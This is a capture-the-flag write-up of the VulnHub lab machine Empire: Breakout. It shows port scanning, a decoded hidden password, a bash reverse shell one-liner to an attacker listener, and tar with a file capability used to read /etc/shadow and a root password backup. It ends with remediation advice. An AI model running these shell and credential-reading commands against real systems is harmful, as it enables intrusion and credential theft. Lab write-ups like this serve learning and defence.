# Empire: Breakout

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-16 |
| **Techniques** | Enumeration, Brute Force, Reverse Shell, Privilege Escalation, Credential Reuse |
| **Tools** | nmap, smbclient, ffuf, netcat |

> **Empire: Breakout** (VulnHub, Linux) — a Webmin/Usermin box. The web root's HTML source hid a **BrainFuck**-encoded password, and fuzzing the login gave the username `cyber`. Those logged into Usermin on port 20000, whose built-in terminal gave a reverse shell. Root came from a **Linux capability**: a copy of `tar` in the home directory carried `cap_dac_read_search`, letting it read any file on disk — I read `/var/backups/.old_pass.bak`, which held root's old password, and `su`'d to root.

## Target & scope

- **Target:** `192.168.56.252` (VirtualBox host-only network; VulnHub Empire: Breakout).
- **Goal:** get root. Black-box, single host.

## Enumeration

```bash
sudo nmap -sV -p- 192.168.56.252
```

```txt
80/tcp    open  http        Apache httpd 2.4.51 ((Debian))
139/tcp   open  netbios-ssn Samba smbd 4.6.2
445/tcp   open  netbios-ssn Samba smbd 4.6.2
10000/tcp open  http        MiniServ 1.981 (Webmin httpd)
20000/tcp open  http        MiniServ 1.830 (Webmin httpd)
```

Port 10000 is **Webmin**, port 20000 is **Usermin**. SMB was a dead end.

## Foothold — credentials hidden in the page source

The HTML source carries a **BrainFuck** block:

```txt
++++++++++[>+>+++>+++++++>++++++++++<<<<-]>>++++++++++++++++.++++.>>+++++++++++++++++.----.<++++++++++.-----------.>-----------.++++.<<+.>-.--------.++++++++++++++++++++.<------------.>>---------.<<++++++.++++++.
```

Decoding gives the password: `.2uqPEfj3D<P'a-3`

Fuzzing with **ffuf** found the username: `cyber`

## Exploitation — Usermin terminal → reverse shell

```bash
# attacker
nc -lvnp 4444
# in the Usermin terminal
bash -i >& /dev/tcp/192.168.56.1/4444 0>&1
```

Shell as **cyber**.

## Privilege escalation — a capability on tar

```bash
getcap -r / 2>/dev/null
# /home/cyber/tar  cap_dac_read_search=ep
```

`cap_dac_read_search` bypasses file-read permission checks:

```bash
./tar cvf shadow.tar /etc/shadow
./tar -xvf shadow.tar
cat etc/shadow

./tar cvf backup.tar /var/backups 2>/dev/null
./tar -xvf backup.tar
cat var/backups/.old_pass.bak
```

Root's old password: `Ts&4&YurgtRX(=~h`

```bash
su     # password: Ts&4&YurgtRX(=~h
# id -> uid=0(root)
```

## Proof

```txt
# whoami
root
```

The user flag was `user.txt` in `/home/cyber`; the root flag is under `/root/`.

## Remediation

- Don't hide secrets in client-side source. Encoding (BrainFuck) is not encryption.
- Don't expose outdated Webmin/Usermin on the network.
- **Don't grant powerful file capabilities** like `cap_dac_read_search` on a user-writable binary. Audit with `getcap -r /`.
- Never leave old credentials in `/var/backups`.

## Lessons & what I looked up

- **Read the page source.** The foothold password was BrainFuck-encoded in an HTML comment.
- **Linux capabilities are their own privesc class.** `getcap -r /` is now part of my enumeration.
- **Old-password backups.** A still-valid root password sitting in `/var/backups`.

---

Related: Concept: Shells (Bind, Reverse & Listeners) · Concept: Linux Privilege Escalation · Concept: Reconnaissance (Passive & Active)
